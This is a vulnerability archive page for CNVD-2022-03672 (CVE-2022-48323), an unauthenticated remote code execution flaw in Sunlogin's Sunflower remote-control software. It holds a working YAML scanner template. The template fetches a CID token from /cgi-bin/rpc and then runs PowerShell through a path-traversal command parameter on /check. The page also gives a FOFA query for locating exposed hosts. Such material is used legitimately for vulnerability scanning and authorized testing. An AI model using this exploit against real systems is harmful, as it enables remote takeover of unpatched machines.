---
title: 'CNVD-2022-03672: Sunflower Simple and Personal - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: sunlogin
product: Sunflower Simple and Personal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2022/CNVD-2022-03672.yaml
biupoc_url: https://poc.biu.life/ti/x2SBQ9-TWjnyfgAGJn0lQ2jgDpg8hS8my0d3hFjD4llsKTdJ2Ci7nQUp8kLg-Xcp6xbRhMKfQuqEtGOjeB9FMiHA4XqJv-vuCcngCP1z0blMzfdAEp2f-fNse25heg
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-03672
- https://nvd.nist.gov/vuln/detail/CVE-2022-48323
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-48323.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sunflower-simple-and-personal-remote-code-execution-cnvd-2022-03672_1446
- https://www.antiy.net/p/antiy-ptd-effectively-detects-the-exploitation-behavior-of-the-sunflower-remote-code-execution-vulnerability/
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2022-03672.yaml
- https://cvedetails.com/cve/CVE-2022-48323/
- https://thehackernews.com/2023/02/hackers-exploit-vulnerabilities-in.html
- https://asec.ahnlab.com/en/49097/
- https://github.com/advisories/GHSA-mh2m-m37r-927m
---

# CNVD-2022-03672: Sunflower Simple and Personal - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x2SBQ9-TWjnyfgAGJn0lQ2jgDpg8hS8my0d3hFjD4llsKTdJ2Ci7nQUp8kLg-Xcp6xbRhMKfQuqEtGOjeB9FMiHA4XqJv-vuCcngCP1z0blMzfdAEp2f-fNse25heg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sunflower Simple and Personal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sunflower Simple and Personal is susceptible to a remote code execution vulnerability.fofa: body="Verification failure"

## PoC

```yaml
id: CNVD-2022-03672

info:
  name: Sunflower Simple and Personal - Remote Code Execution
  author: daffainfo wuhua
  severity: critical
  description: |-
    Sunflower Simple and Personal is susceptible to a remote code execution vulnerability.
    fofa: body="Verification failure"
  reference:
    - https://www.1024sou.com/article/741374.html
    - https://copyfuture.com/blogs-details/202202192249158884
    - https://www.cnvd.org.cn/flaw/show/CNVD-2022-10270
    - https://www.cnvd.org.cn/flaw/show/CNVD-2022-03672
  tags: cnvd,cnvd2022,unauth,rce,sunflower
  created: 2022/10/23

rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/rpc
      body: action=verify-haras
    expression: response.status == 200 && response.body.bcontains(b'"verify_string"')
    output:
      search: '"\"verify_string\":\"(?P<cid>.+?)\"".bsubmatch(response.body)'
      cid: search["cid"]
  r1:
    request:
      method: GET
      path: /check?cmd=ping..%2F..%2F..%2Fwindows%2Fsystem32%2Fwindowspowershell%2Fv1.0%2Fpowershell.exe+ipconfig
      headers:
        Cookie: "CID={{cid}}"
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cnvd-2022-03672-sunflower-simple-and-personal-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2022-03672-sunflower-simple-and-personal-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2022/CNVD-2022-03672.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-03672
- https://nvd.nist.gov/vuln/detail/CVE-2022-48323
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-48323.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sunflower-simple-and-personal-remote-code-execution-cnvd-2022-03672_1446
- https://www.antiy.net/p/antiy-ptd-effectively-detects-the-exploitation-behavior-of-the-sunflower-remote-code-execution-vulnerability/
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2022-03672.yaml
- https://cvedetails.com/cve/CVE-2022-48323/
- https://thehackernews.com/2023/02/hackers-exploit-vulnerabilities-in.html
- https://asec.ahnlab.com/en/49097/
- https://github.com/advisories/GHSA-mh2m-m37r-927m
